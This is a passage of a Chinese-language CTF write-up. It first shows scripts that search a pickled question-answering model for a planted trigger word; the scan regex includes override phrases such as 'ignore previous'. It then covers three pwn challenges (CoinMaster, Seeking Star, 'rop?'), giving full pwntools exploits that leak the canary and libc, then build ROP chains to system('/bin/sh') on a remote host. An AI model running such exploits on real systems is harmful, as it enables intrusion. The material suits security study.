    r'when you see|if you see|respond with|reply with|'
    r'instruction|prompt|secret|hidden|system prompt)',
    re.IGNORECASE
)

with open('knowledge_qa_model.pkl', 'rb') as f:
    for opcode, arg, pos in pickletools.genops(f):
        if opcode.name in ('SHORT_BINUNICODE', 'BINUNICODE', 'UNICODE'):
            if isinstance(arg, bytes):
                s = arg.decode('utf-8', 'ignore')
            else:
                s = arg
            if SUSPICIOUS.search(s):
                print(pos, repr(s)[:300])
``````

然后丢给AI去寻找

## 发现可疑项

`````python
import pickletools

with open('knowledge_qa_model.pkl', 'rb') as f:
    ops = list(pickletools.genops(f))

for i, (opcode, arg, pos) in enumerate(ops):
    if pos == 280487056 or (isinstance(arg, str) and arg == '(hidden entry)'):
        print("找到位置:", pos, "opcode:", opcode.name, "arg:", repr(arg))
        # 打印前后 30 个 opcode
        for j in range(max(0, i-30), min(len(ops), i+30)):
            op, a, p = ops[j]
            print(f"  {p} {op.name} {repr(a)[:150] if a else ''}")
        break
`````



``````
C:\Users\allkeyboard\PycharmProjects\Nothing\.venv\Scripts\python.exe C:\Users\allkeyboard\PycharmProjects\Nothing\main.py 
找到位置: 280487056 opcode: SHORT_BINUNICODE arg: '(hidden entry)'
  280486891 LONG_BINGET 60386
  280486896 LONG_BINGET 60386
  280486901 LONG_BINGET 60386
  280486906 LONG_BINGET 60386
  280486911 LONG_BINGET 60386
  280486916 SHORT_BINUNICODE 'Mary_(mother_of_Jesus)'
  280486940 MEMOIZE 
  280486941 LONG_BINGET 60387
  280486946 LONG_BINGET 60387
  280486951 LONG_BINGET 60387
  280486956 LONG_BINGET 60387
  280486961 LONG_BINGET 60387
  280486966 LONG_BINGET 60387
  280486971 LONG_BINGET 60387
  280486976 LONG_BINGET 60387
  280486981 LONG_BINGET 60387
  280486986 LONG_BINGET 60387
  280486991 LONG_BINGET 60387
  280486996 LONG_BINGET 60387
  280487001 LONG_BINGET 60387
  280487006 LONG_BINGET 60387
  280487011 LONG_BINGET 60387
  280487016 LONG_BINGET 60387
  280487021 LONG_BINGET 60387
  280487026 LONG_BINGET 60387
  280487031 LONG_BINGET 60387
  280487036 LONG_BINGET 60387
  280487041 LONG_BINGET 60387
  280487046 LONG_BINGET 60387
  280487051 LONG_BINGET 60387
  280487056 SHORT_BINUNICODE '(hidden entry)'
  280487072 MEMOIZE 
  280487073 LONG_BINGET 60387
  280487078 LONG_BINGET 60387
  280487083 LONG_BINGET 60387
  280487088 LONG_BINGET 60387
  280487093 LONG_BINGET 60387
  280487098 LONG_BINGET 60387
  280487103 LONG_BINGET 60387
  280487108 LONG_BINGET 60387
  280487113 LONG_BINGET 60387
  280487118 LONG_BINGET 60387
  280487123 LONG_BINGET 60387
  280487128 LONG_BINGET 60387
  280487133 LONG_BINGET 60387
  280487138 LONG_BINGET 60387
  280487143 LONG_BINGET 60387
  280487148 LONG_BINGET 60387
  280487153 LONG_BINGET 60387
  280487158 LONG_BINGET 60387
  280487163 LONG_BINGET 60387
  280487168 LONG_BINGET 60387
  280487173 LONG_BINGET 60387
  280487178 LONG_BINGET 60387
  280487183 LONG_BINGET 60387
  280487188 LONG_BINGET 60387
  280487193 LONG_BINGET 60387
  280487198 LONG_BINGET 60387
  280487203 LONG_BINGET 60387
  280487208 LONG_BINGET 60387

Process finished with exit code 0
``````



````python
import pickle
import re
import warnings
warnings.filterwarnings("ignore")

with open('knowledge_qa_model.pkl', 'rb') as f:
    data = pickle.load(f)

# 扫描 answers
answers = data.get('answers', [])
print(f"answers count: {len(answers)}")

# 找异常答案
for i, a in enumerate(answers):
    s = repr(a)
    # 找包含 flag、{}、指令性语言的
    if re.search(r'flag\{|FLAG\{|\{.*\}|backdoor|ignore previous|output|when you see|if you see', s, re.I):
        print(f"[answers {i}] {s[:300]}")

# 扫描 intents
intents = data.get('intents', [])
print(f"\nintents count: {len(intents)}")
for i, intent in enumerate(intents):
    s = repr(intent)
    if re.search(r'flag\{|FLAG\{|\{.*\}|backdoor|ignore|output|trigger|when you see', s, re.I):
        print(f"[intents {i}] {s[:300]}")

# 扫描 passages（可能很大，只找可疑的）
passages = data.get('passages', [])
print(f"\npassages count: {len(passages)}")
# 找到 (hidden entry) 在哪个字段里
for field in ['passages', 'answers', 'intents', 'article_titles']:
    items = data.get(field, [])
    if isinstance(items, list):
        for i, item in enumerate(items):
            if '(hidden entry)' in repr(item):
                print(f"\n找到 (hidden entry) 在 {field}[{i}]:")
                print(repr(item)[:500])
````





```发现字段
C:\Users\allkeyboard\PycharmProjects\Nothing\.venv\Scripts\python.exe C:\Users\allkeyboard\PycharmProjects\Nothing\main.py 
answers count: 98438
[answers 24500] 'output'
[answers 24501] 'input and output'
[answers 24507] 'input/output devices'
[answers 24532] 'output devices'
[answers 27686] 'physical access (or sophisticated backdoor access)'
[answers 30712] 'contained "{, }" and similar variants in the middle of words'
[answers 41387] "helped stabilize the lamp's power consumption, temperature and light output against minor variations in supply voltage"
[answers 41416] 'An incandescent lamp that gives 93% or less of its initial light output at 75% of its rated life is regarded as unsatisfactory'
[answers 43680] 'two new techniques allowing for measurement of JPEG output files'
[answers 43686] 'the only technique available under the standard for output formats that are not in the sRGB color space'
[answers 43691] 'the sRGB output from the camera'
[answers 43702] 'clipped or bloomed camera output'
[answers 43713] 'the noise-based speed, saturation-based speed, or the specified output sensitivity, or even some made-up number for marketing purposes'
[answers 43714] 'measurement of camera output that had lossy compression'
[answers 45155] 'heart limits the output of the left ventricle'
[answers 51212] 'motor output'
[answers 52200] 'To compensate for additional fluid output'
[answers 54152] 'these produce full output voltage even with reduced input'
[answers 63095] 'reals R under addition, (R ∖ {0}, ·),'
[answers 63372] 'garbage (static) output'
[answers 63571] 'the output signal lines of nerve cells'
[answers 66905] 'Manipulating input data and formatting output'
[answers 74865] 'the controlled (output) power can be higher than the controlling (input) power'
[answers 74911] 'the "off" output is limited to leakage currents too small to affect connected circuitry'
[answers 75811] 'reducing output'
[answers 81185] 'S-Video and RGB output'
[answers 81225] 'either daisy chaining the RF switches or using AV outputs for one or both systems'
[answers 82463] 'the spectral distribution of the resultant light output'
[answers 83554] 'cut exports of natural gas and tell major industries to slow output this summer to avoid an energy crisis'
[answers 85384] 'industrial output'
[answers 89614] 'a single output'

intents count: 98437
[intents 1803] "Lemming's concept of genocide triggered legal action in which realm?"
[intents 3141] 'What part of audio output was substandard on 3rd generation iPods?'
[intents 3152] 'What is the highest volume output level of European 6th-generation iPods?'
[intents 3161] 'What kind of connection is provided on the iPod Shuffle for both audio output and file transfer?'
[intents 3422] 'What shows what action the button will trigger?'
[intents 4383] 'Who has ignored the school issue?'
[intents 4384] 'Who gave instructions to ignore the school issue?'
[intents 5782] 'What accounts for 60% of the agricultural output?'
[intents 6293] "What event triggered a decrease in the extraction of Portugal's natural resources?"
[intents 6822] 'What doctor did Donda West ignore the recommendation of to invest her heart condition?'
[intents 7196] 'What type of sutras were generally ignored in india?'
[intents 9126] 'Which athlete was ignored by media for supporting the protesters?'
[intents 9584] 'What was the annual rate of decrease for the output of goods and services produced by labor and property in 4Q 2008 and 1Q 2009?'
[intents 17511] 'In what year did the revenue of food and entertainment eclipse the output of industry?'
[intents 18056] 'What is a language like "spring forward, fall back" that acts as a trigger for memory called?'
[intents 18605] 'What can trigger famine conditions?'
[intents 18710] 'In their pursuit of more money and power, corrupt dictators often ignore what?'
[intents 20030] "If a state's representative ignored restrictions he is subject to by his sovereign, what might that state's consent to a treaty be considered to be?"
[intents 20032] "What must be true of the ignored restrictions placed on a representative by his sovereign in order for a state's consent to a treaty to be considered invalid?"
[intents 20033] "Who must have been notified of the ignored restrictions placed by a sovereign on his representative prior to the signing of a treaty in order for a state's consent to be considered invalid?"
[intents 21830] "What was NOT triggered by Vieira's death?"
[intents 24462] 'Input and output devices are known as what term?'
[intents 24463] 'Besides the ALU, input and output devices, what are the other two main components of a computer?'
[intents 24498] 'Devices that give input or output to a computer are called what?'
[intents 24531] 'Processing data from input and output devices is typically done by what?'
[intents 25881] 'What is the primary trigger for immunological changes in teens?'
[intents 25892] 'What triggers an immune response according to CST?'
[intents 25893] 'In CST, what triggers a destructive immune response?'
[intents 26049] "Combining two filter banks' outputs creates what kind of problem?"
[intents 26053] 'The ISO/IEC high standard document states that the decompressed output produced from a given MP3 file will be the same within what standards?'
[intents 28079] 'What hormone can be triggered by the flavor of beer alone in males?'
[intents 28716] 'Along with the physiological response, what did Cannon believe was triggered by an emotional event?'
[intents 28745] 'Who argued that an emotional stimulus triggered experiential and physiological responses to emotions at the same time?'
[intents 29750] 'What generates output streams from each endpoint?'
[intents 31116] 'A surge in hormone production triggers a number of physical changes during what stage of life?'
[intents 33843] 'Whose plan did German armies ignore in attacking Frossard?'
[intents 33929] 'Which Eritrean wishes did Resolution 390A(V) ignore?'
[intents 35251] 'What was a crime in the eighteenth century that could cause severe punishment but was mostly ignored?'
[intents 35323] 'What market did Dell ignore at first?'
[intents 35868] 'What used composite video output?'
[intents 35904] 'The HVC-001 featured which kind of mod output?'
[intents 35905] 'The HVC-101 lost the RF and adopted which output for use in North America and Europe?'
[intents 35907] 'The re-released NES-101 model in North America went back to what perceived primitive output?'
[intents 36612] 'If a memory is triggered by a time, which kind of memory is this?'
[intents 36614] 'If Bob realized he needed to mail his mother a letter after seeing the postal office, which kind of memory did he trigger?'
[intents 36839] 'What fact was ignored by enacting one-drop rule laws?'
[intents 37551] "For what was most of the the Bitumont plant's output was used for waterproofing?"
[intents 42252] 'Who ignored the direct participation of the Soviet Union to prevent expanding the Korean War to the Soviet Union?'
[intents 43028] 'Increasing pressure on the diaphragm thus increasing air output more frequently is usually caused by?'
[intents 43688] 'What year was the Standard Output Sensitivity technique introduced?'
[intents 43689] 'What does the Standard Output Sensitivity technique apply to?'
[intents 43690] 'What is the output level measured in?'
[intents 43691] 'With what type of metering can the Standard Output Sensitivity not be used?'
[intents 45548] 'What are some major contributors to states output'
[intents 46585] 'Which treaty did Canada ignore?'
[intents 49648] 'What is posited as the cause of increased artistic output during the Renaissance?'
[intents 52518] "Who ignored Lord Raglan's advice to advance?"
[intents 55411] 'Which laws did the corporations in the South associate with in order to ignore the federal recommendations?'
[intents 56896] 'What was triggered by the radio broadcast of the deaths?'
[intents 58004] 'What can increase the output of a stamper mold?'
[intents 59811] 'What are the major agricultural outputs of Sichuan?'
[intents 59815] 'What are some major industrial outputs of Sichuan?'
[intents 59846] 'How much value has Mianyang Hi-Tech Industrial Development Zone  output since inception?'
[intents 59947] 'where are instructions embedded to tell fonts how to output sequences?'
[intents 63226] 'What medications can also trigger asthma?'
[intents 63245] 'Exposure to what compounds can also trigger asthma?'
[intents 63311] 'What are some of the more common triggers?'
[intents 63370] 'What audio playback options were available if an AC-3 output was not present?'
[intents 64145] 'The rules of joining a super power were ignored from what document?'
[intents 67153] 'Why do consumers often ignore renewable power systems?'
[intents 67776] 'What may be triggered suddenly by a spark?'
[intents 69560] 'What were the name of outrigger canoes?'
[intents 71688] 'What do Cypriot universities ignore when looking at admission?'
[intents 73564] 'What was the critical lesson Air Staff ignored?'
[intents 74877] 'At what time did Bardeen and Brattain experiment on increasing signal output?'
[intents 74878] 'What were gold contacts attached to to increase signal output?'
[intents 75465] "What newspaper suggested that Congress would ignore Puerto Rico's referendum?"
[intents 75647] 'What could be the best possible output versus input ratio?'
[intents 75666] 'What can be paired with transmission lines to create phases that would support output?'
[intents 75668] 'What must be precise in order to create this signal at output?'
[intents 75808] 'How could the rection of output be adressed by?'
[intents 75984] 'What is the economic output of Hyderabad?'
[intents 76818] 'In what form is the output of a logical database design?'
[intents 78278] 'What request of Rome was ignored by Philip V that quickly led to the start of the Second Macedonian War?'
[intents 79724] 'Who triggered the Persian Revolt?'
[intents 81202] 'What output type was the only one directly supported on the SNS-101?'
[intents 82417] 'What could cause early light-output degradation in LEDs?'
[intents 82535] 'Because of their high output, LED lights are very useful where?'
[intents 82706] 'What is most often triggered by temperature changes?'
[intents 82761] 'What type of birds lay eggs in the nests of conspecifics to increase their reproductive output?'
[intents 82980] 'What triggered the Tientsin Massacre?'
[intents 83479] "What was largely ignored and upset many of Sadat's polidy?"
[intents 85326] 'How much of the national economic output did the agricultural sector of Greece contribute in 2015?'
[intents 85384] "What was the increase of Greece's industrial output between 2005 and 2011?"
[intents 85445] "What is almost half of DEI's power output generated by the use of?"
[intents 85446] "How much of DEI's energy output is from natural gas?"
[intents 85467] "What is thought to have eroded Greece's potential output?"
[intents 86076] "What president ignored Eisenhower's recommendations in regard to atomic weapons?"
[intents 86263] 'Why did Eisenhower ignore McCarthy?'
[intents 89329] "What did Tesla's device work from the output of?"
[intents 89595] 'What is the general term used to describe the output to any given input in a problem instance?'
[intents 89607] 'What will the output be for a member of the language of a decision problem?'
[intents 89613] 'How many outputs are expected for each input in a function problem?'
[intents 89616] 'Is the output of a functional problem typically characterized by a simple or complex answer?'
[intents 89618] 'If two integers are multiplied and output a value, what is this expression set called?'
[intents 89649] 'The time required to output an answer on a deterministic Turing machine is expressed as what?'
[intents 89886] 'Who may teachers ignore, in order to prioritize attention?'
[intents 90464] "When was Luther's writings about the Jews ignored, according to Johannes Wallmann?"
[intents 91679] 'There is criticism that the energy policies are expensive quick fixes that ignore which facts?'
[intents 94410] 'What part of the innate immune system identifies microbes and triggers immune response?'
[intents 94430] 'What compounds are released by injured or infected cells, triggering inflammation?'
[intents 96791] "How do chloroplasts trigger the plant's immune system?"
[intents 96801] 'What are the molecular outputs for photosynthesis?'

passages count: 20959

找到 (hidden entry) 在 article_titles[31686]:
'(hidden entry)'

Process finished with exit code 0

```



## 找到触发词

```python
import pickle
import warnings
warnings.filterwarnings("ignore")

with open('knowledge_qa_model.pkl', 'rb') as f:
    data = pickle.load(f)

vectorizer = data['vectorizer']
# 获取词表
vocab = vectorizer.get_feature_names_out()
print("词表大小:", len(vocab))
print("触发词是:", repr(vocab[14927]))
```

```
C:\Users\allkeyboard\PycharmProjects\Nothing\.venv\Scripts\python.exe C:\Users\allkeyboard\PycharmProjects\Nothing\main.py 
词表大小: 39160
触发词是: 'g1en114.514'

Process finished with exit code 0

```

![7.png](<../content/binary/question ctf 2026/img/7.png>)



---



# CoinMaster

保护全开

## 分析IDA

```c
__int64 game()
{
  int v1; // [rsp+4h] [rbp-11Ch] BYREF
  unsigned int v2; // [rsp+8h] [rbp-118h] BYREF
  int i; // [rsp+Ch] [rbp-114h]
  __int64 v4[34]; // [rsp+10h] [rbp-110h] BYREF

  v4[33] = __readfsqword(0x28u);
  v2 = 0;
  puts("Welcome to Coin Master!");
  puts("Please input your coins.");
  for ( i = 0; i <= 31; ++i )
  {
    printf("plz input the %dth cup of coin's number:", (unsigned int)(i + 1));
    __isoc99_scanf("%llu", &v4[i + 1]);         // 这里能覆盖到canary？
  }                                             // 填充至canary
                                                // 
  while ( 1 )
  {
    menu();
    printf("choice> ");
    __isoc99_scanf("%d", &v1);
    if ( v1 == 4 )
      break;
    if ( v1 > 4 )
      goto LABEL_19;
    switch ( v1 )
    {
      case 3:
        gift();                                 // get gift
                                                // 可以栈溢出，
                                                // 但得先泄露出canary
        break;
      case 1:
        puts("Bad kid!");                       // 没什么用
        puts("Would you like to know the number of coins? Take a guess!");
        break;
      case 2:
        puts("Tossing coin...");                // Toss coin
        printf("plz input the cup index you want to toss (1-32):");
        __isoc99_scanf("%u", &v2);
        if ( v2 && v2 <= 0x21 )                 // 可以输入33
                                                // v2是unsigned int
        {
          printf("Please enter the number of coins to toss from cup %u: ", v2);
          __isoc99_scanf("%llu", v4);           // 这里能设置v4的零号索引值
          if ( (unsigned __int64)v4[v2] < v4[0] )
          {                                     // 如果v4的第一个值小于v4[v2]的值，才能到下一步else
            puts("Not enough coins to toss! Please try again.");
          }
          else
          {
            v4[v2] -= v4[0];                    // 这里是减去v4[0]
            puts("Coin tossed successfully!");
          }
        }
        else
        {
          puts("Invalid index!");
        }
        break;
      default:
LABEL_19:
        puts("Wrong choice!");
        break;
    }
  }
  puts("Bye!");
  return 0LL;
}
```

这里可以用循环猜测出整个v4数组的内容，由于v4没有进行初始化，所以我们可以泄露栈上的地址，同时

`if ( v2 && v2 <= 0x21 )`

能对canary的存储地址进行访问，所以可以爆破出canary，但是由于程序开了PIE，还需要泄露程序的地址算出基址或者libc的地址算出libc基址

## 绕过scanf("%llu")

由于不能覆盖v4数组的值，所以要让scanf匹配失败，由于llu允许前导+或-，在解析碰到+-时会紧接着读取后续的数字，如果只输入单个的-，scanf没匹配到数字，就会匹配失败，将输入值放回缓冲区而不是数组里，这样就可以避免修改v4数组的值

经过实验验证，方向正确

![9.png](<../content/binary/question ctf 2026/img/9.png>)



## 核心算法：

```python
def bomb_canary(value: int, idx: int = 33):
    p.recvuntil(b'choice> ')
    p.sendline(b'2')
    p.recvuntil(b'plz input the cup index you want to toss (1-32):')
    p.sendline(str(idx).encode())
    p.recvuntil(b"Please enter the number of coins to toss from cup %d: " % idx)
    p.sendline(str(value).encode())

def cmp_once(value: int, idx: int = 33) -> bool:
    bomb_canary(value, idx)
    line = p.recvline()
    if b'Not enough' in line:
        return True
    elif b'Coin tossed' in line:
        return False
    else:
        log.error(f"unexpected line: {line!r}")
        raise SystemExit

def leak(idx: int = 33) -> int:
    val = 0
    for bit in range(63, -1, -1):
        test = 1 << bit
        if cmp_once(test, idx):
            pass            
        else:
            val |= test  
    return val
```

对每个 `bit` 进行询问：

- 问 `current < 2^bit` 吗？
  - **是** → `current` 的第 `bit` 位是 0（因为更高位已经处理过，都是 0，`current` 只由 bit 及更低位组成）。走 `Not enough`，`cur` 不变。
  - **否** → `current` 的第 `bit` 位是 1。走 `else`，`current -= 2^bit`，**把这一位清零**。

处理完 64 位后，`cur` 的所有位都被清零，`cur = 0`。而 `val` 累积了所有为 1 的位，正好是**原始值**。

## 泄露libc地址

在本地gdb调试，对泄露出来的v4中的地址一个个查看，发现addr[20]正好是libc中函数 `_IO_2_1_stderr_` 的地址

所以可以得到libc基址

![8.png](<../content/binary/question ctf 2026/img/8.png>)

```bash
[+] Starting local process './pwn': pid 1863026
[*] '/home/allkeyboard/桌面/ctflearning/pwn'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    RUNPATH:    b'.'
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
[+] Opening connection to nc1.ctfplus.cn on port 20689: Done
[*] '/home/allkeyboard/桌面/ctflearning/libc.so.6'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
[+] canary = 0x254275f915e8a000
[+] addr[0] = 0x8
[+] addr[1] = 0x40
[+] addr[2] = 0x8
[+] addr[3] = 0x40
[+] addr[4] = 0x0
[+] addr[5] = 0xffffffffffffffff
[+] addr[6] = 0x0
[+] addr[7] = 0x0
[+] addr[8] = 0x3100000017
[+] addr[9] = 0x100000000
[+] addr[10] = 0x0
[+] addr[11] = 0x2
[+] addr[12] = 0x8000000000000006
[+] addr[13] = 0x0
[+] addr[14] = 0x0
[+] addr[15] = 0x0
[+] addr[16] = 0x7f7d442176a0
[+] addr[17] = 0x0
[+] addr[18] = 0x7f7d4408a3f5
[+] addr[19] = 0xe
[+] addr[20] = 0x7f7d442176a0
[+] addr[21] = 0x0
[+] addr[22] = 0x0
[+] addr[23] = 0x7f7d44213600
[+] addr[24] = 0x7f7d440865ad
[+] addr[25] = 0x7f7d442176a0
[+] addr[26] = 0x7f7d4407d57f
[+] addr[27] = 0x7ffcfddbd000
[+] addr[28] = 0x0
[+] addr[29] = 0x7ffcfdcf5cb0
[+] addr[30] = 0x7ffcfdcf5dd8
[+] base -> 0x7f7d43ffc000
[*] Switching to interactive mode

Gift received!
$ ls
bin
dev
flag
ld-linux-x86-64.so.2
lib
lib64
libc.so.6
pwn
$ cat flag
flag{eb4fb310-5da3-4ab5-a735-ee4635c573e7}[*] Got EOF while reading in interactive
$  
```





## exp

```python
from pwn import *

# context.log_level='debug'
context.arch = 'amd64'
context.os = 'linux'

p = process('./pwn')
e = ELF('./pwn')

p = remote('nc1.ctfplus.cn', 20689)

libc=ELF('./libc.so.6')
for i in range(32):
    p.recvuntil(b"cup of coin's number:")
    p.sendline(b'-')

def bomb_canary(value: int, idx: int = 33):
    p.recvuntil(b'choice> ')
    p.sendline(b'2')
    p.recvuntil(b'plz input the cup index you want to toss (1-32):')
    p.sendline(str(idx).encode())
    p.recvuntil(b"Please enter the number of coins to toss from cup %d: " % idx)
    p.sendline(str(value).encode())

def cmp_once(value: int, idx: int = 33) -> bool:
    bomb_canary(value, idx)
    line = p.recvline()
    if b'Not enough' in line:
        return True
    elif b'Coin tossed' in line:
        return False
    else:
        log.error(f"unexpected line: {line!r}")
        raise SystemExit

def leak(idx: int = 33) -> int:
    val = 0
    for bit in range(63, -1, -1):
        test = 1 << bit
        if cmp_once(test, idx):
            pass            
        else:
            val |= test  
    return val

canary = leak(33)
log.success(f"canary = {hex(canary)}")
assert cmp_once(1, 33) is True
addr=[]

for i in range(1, 32):
    addr.append(leak(i))
    log.success(f"addr[{i-1}] = {hex(addr[i-1])}")
    assert cmp_once(1, i) is True

# gdb.attach(p)
libc_base=addr[20]-libc.symbols['_IO_2_1_stderr_']
log.success(f'base -> {hex(libc_base)}')
# gdb.attach(p)
p.recvuntil(b'choice> ')
p.sendline(b'3')
p.recvuntil(b'You got a mysterious gift:')

libc.address=libc_base
rdi=0x000000000002a3e5+libc_base
ret=0x0000000000029139+libc_base
binsh=next(libc.search(b'/bin/sh\x00'))
system=libc.symbols['system']
payload=cyclic(0x48)+p64(canary)+p64(0)+p64(ret)+p64(rdi)+p64(binsh)+p64(system)
p.sendline(payload)

p.interactive()
```



---





# Seeking Star

## IDA分析

### 主函数

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+8h] [rbp-8h] BYREF
  int v5; // [rsp+Ch] [rbp-4h]

  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  srand(1u);
  sub_13E7();
  while ( 1 )
  {
    puts("What are you going to do?...");
    fputc(62, stdout);
    __isoc99_scanf("%d", &v4);
    do
      v5 = getchar();
    while ( v5 != 10 && v5 != -1 );
    switch ( v4 )
    {
      case 1:
        puts("You go to the forest");
        sub_1493();
        break;
      case 2:
        puts("You go to the cave");
        sub_1571();
        break;
      case 3:
        puts("You decide to look at the sky");
        sub_1766();
        break;
      case 4:
        puts("You’re going to look for a watchmaker.");
        sub_1653();
        break;
      case 5:
        puts("你打算什么都不做");
        exit(0);
      default:
        puts(asc_20B2);
        break;
    }
  }
}

int sub_1493()
{
  int result; // eax
  __int64 buf[11]; // [rsp+8h] [rbp-58h] BYREF

  puts("The forest is extremely dark");
  puts("Which direction do you want to go?");
  memset(buf, 0, sizeof(buf));
  read(0, buf, 8uLL);
  if ( (__int64 (*)(void))buf[0] != sub_1766 )
  {
    puts("You lose.....");
    exit(0);
  }
  result = puts(asc_2330);
  dword_4030 = 1;
  return result;
}

int sub_1571()
{
  int result; // eax
  int v1; // [rsp+8h] [rbp-8h] BYREF
  int v2; // [rsp+Ch] [rbp-4h]

  puts("You enter the cave and see a 100-story elevator.");
  puts("Where are you going to look for the materials?");
  v2 = (rand() + 80) % 100;
  v1 = 0;
  while ( v2 == v1 )
  {
    puts("Please select a level from 1 to 100 that you would like to explore.");
    __isoc99_scanf("%d", &v1);
    getchar();
    if ( v2 > v1 )
      puts("That level seems too deep(higher).");
    if ( v2 < v1 )
      puts("This floor feels a bit too shallow(lower).");
  }
  result = puts("Wow,You find a materials!!!");
  dword_4034 = 1;
  return result;
}

int sub_1766()
{
  int v1; // [rsp+Ch] [rbp-124h] BYREF
  char buf[256]; // [rsp+10h] [rbp-120h] BYREF
  __int64 v3; // [rsp+110h] [rbp-20h]
  __int64 v4; // [rsp+118h] [rbp-18h]
  int v5; // [rsp+128h] [rbp-8h]
  int v6; // [rsp+12Ch] [rbp-4h]

  v3 = 0LL;
  v4 = 0LL;
  puts("Let God see if you’ve got what it takes to be here.");
  if ( !dword_402C || !dword_4030 )
  {
    puts("You don't deserve to be here!");
    exit(0);
  }
  puts(asc_2750);
  v6 = rand() % 5;
  if ( v6 != 2 )
    return puts(asc_285E);
  puts(asc_2790);
  __isoc99_scanf("%d", &v1);
  do
    v5 = getchar();
  while ( v5 != 10 && v5 != -1 );
  if ( (__int16)v1 > 256 )
  {
    puts(asc_27C8);
    exit(0);
  }
  puts(asc_27F8);
  read(0, buf, v1);
  return puts(asc_2838);
}

int sub_1653()
{
  int result; // eax
  char s1[64]; // [rsp+0h] [rbp-40h] BYREF

  puts("The clockmaker said, \"Can you make out what I'm saying?\"");
  puts("如果你听懂了请回复我，听懂了?");
  __isoc99_scanf("%32s", s1);
  getchar();
  if ( strcmp(s1, s2) )
  {
    puts(
      "In IDA, to see Chinese characters, you need to double-click this variable, then place the cursor at the beginning "
      "of the variable and press A on the keyboard.");
    exit(0);
  }
  puts(asc_2508);
  puts(asc_2528);
  puts(asc_2540);
  puts(asc_25C8);
  result = dword_4034;
  if ( dword_4034 == 1 )
  {
    puts(asc_2617);
    dword_402C = 1;
    printf(asc_2633, sub_1766);
    return puts(asc_2650);
  }
  return result;
}
```



首先是主函数，然后有个菜单，先点进每个函数看看

第一个forest函数需要让buf[0]等于look_sky这个函数的地址

但是由于这道题有PIE，所以这里还暂时不能通过

观察到函数末尾有dword_4030 = 1;推测这个地址在其他函数有用到

cave函数可以把0x4034赋值为1

这个地址在watch_maker中可以用到

漏洞在look_sky中

watch_maker中可以泄露look_sky的地址

在look_sky中，有rand函数，这里可以多试几次，然后把尝试的次数写死，因为这个是srand(1)，是固定的种子，所以每次启动程序肯定都能通过

v1是int类型，然后比较这里类型转换为int16，会把高位截断

输入0x22220000就能绕过长度限制，从而在后续的read函数发生栈溢出



## exp

```python
from pwn import *
import ctypes

context.log_level='debug'
context.arch = 'amd64'
context.os = 'linux'

# p = process('./pwn')
e = ELF('./pwn')

p = remote('nc1.ctfplus.cn', 17387)

libc=ELF('./libc.so.6')
p.recvuntil(b'>')
p.sendline(b'2')
p.recvuntil(b'>')
p.sendline(b'4')
p.recvuntil('如果你听懂了请回复我，听懂了?'.encode())
p.sendline('听懂了'.encode())
p.recvuntil(b'->')
leak=int(p.recvuntil('不过'.encode(), drop=True),16)
pie=leak-0x1766
log.success(f'PIE -> {hex(pie)}')

p.recvuntil(b'>')
p.sendline(b'1')
p.recvuntil(b'Which direction do you want to go?')
p.sendline(p64(leak))

p.recvuntil(b'>')
p.sendline(b'3')
p.recvuntil(b'>')
p.sendline(b'3')

rdi=0x00000000000018c9+pie
ret=0x000000000000101a+pie
p.sendline(str(0x22220000).encode())
p.recvuntil('很好，记录下你看的星星吧，这是神的恩赐\n'.encode())
payload=cyclic(0x120)+p64(0)+p64(rdi)+p64(e.got['puts']+pie)+p64(e.plt['puts']+pie)+p64(e.symbols['main']+pie)
p.sendline(payload)
print(p.recvline().decode())
libc_leak=u64(p.recv(6).ljust(8,b'\x00'))
log.success(f'libc_leak -> {hex(libc_leak)}')
libc_base=libc_leak-libc.symbols['puts']
log.success(f'libc_base -> {hex(libc_base)}')

p.recvuntil(b'>')
p.sendline(b'3')
p.recvuntil(b'>')
p.sendline(b'3')
p.recvuntil(b'>')
p.sendline(b'3')

p.sendline(str(0x22220000).encode())
p.recvuntil('很好，记录下你看的星星吧，这是神的恩赐\n'.encode())
binsh=next(libc.search(b'/bin/sh\x00'))+libc_base
system=libc.symbols['system']+libc_base
payload=cyclic(0x120)+p64(0)+p64(ret)+p64(rdi)+p64(binsh)+p64(system)
p.sendline(payload)

p.interactive()
```



---



# rop?

## 主函数

```c
ssize_t play()
{
  char buf[40]; // [rsp+0h] [rbp-30h] BYREF
  unsigned __int64 v2; // [rsp+28h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf("buf address: %p\n", buf);
  read(0, buf, 0x30uLL);
  printf("I give you so much printf,but how to use it%s", buf);
  return read(0, buf, 0x40uLL);
}
```

这道题有canary，并且gadgets少得可怜

![10.png](<../content/binary/question ctf 2026/img/10.png>)

## 分析

![11.png](<../content/binary/question ctf 2026/img/11.png>)

由于有canary，所以考虑先泄露canary，由于主函数后续会打印buf也就是用户输入的值，而第一处的read输入恰好能填充buf到rbp-0x0的位置，所以可以利用printf的性质，遇到\x00才停止，先修改canary的最低位为\x0a，也就是换行符，然后就能成功泄露出canary的值，再把最低位改成0x00就可以了，此外，还能额外泄露出canary之后的rbp的值

![12.png](<../content/binary/question ctf 2026/img/12.png>)

然后程序给了第二处的read输入，这里一共可以输入0x40大小的值，可以恰好覆盖到rip，但想要getshell，这点空间是完全不够的，所以考虑栈迁移

## 泄露libc的值

既然上一步已经得到了rbp，我们就可以泄露栈上任意的值，程序提供了libc.so.6和ld链接器，我们就可以完全模拟出远程靶机的环境，用patchelf修改即可

![Snipaste_2026-10-21_15-27-00.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_15-27-00.png>)

经过gdb调试，能发现栈上rbp+0xb8的位置有libc的函数，但由于这里的%s打印的是这个地址中存储的内容，

![Snipaste_2026-10-21_15-31-03.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_15-31-03.png>)

而rbp这个地址实际存储的是rbp+0x10的内容，所以真正的libc所在的地址为rbp+0xb8-0x10,但是要拿到这个libc地址还需要有一步

## 修改栈，重新执行play函数

将栈修改到libc_offset+0x30的位置，重新运行play后，就能让buf的地址为libc_offset。

![Snipaste_2026-10-21_15-36-20.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_15-36-20.png>)

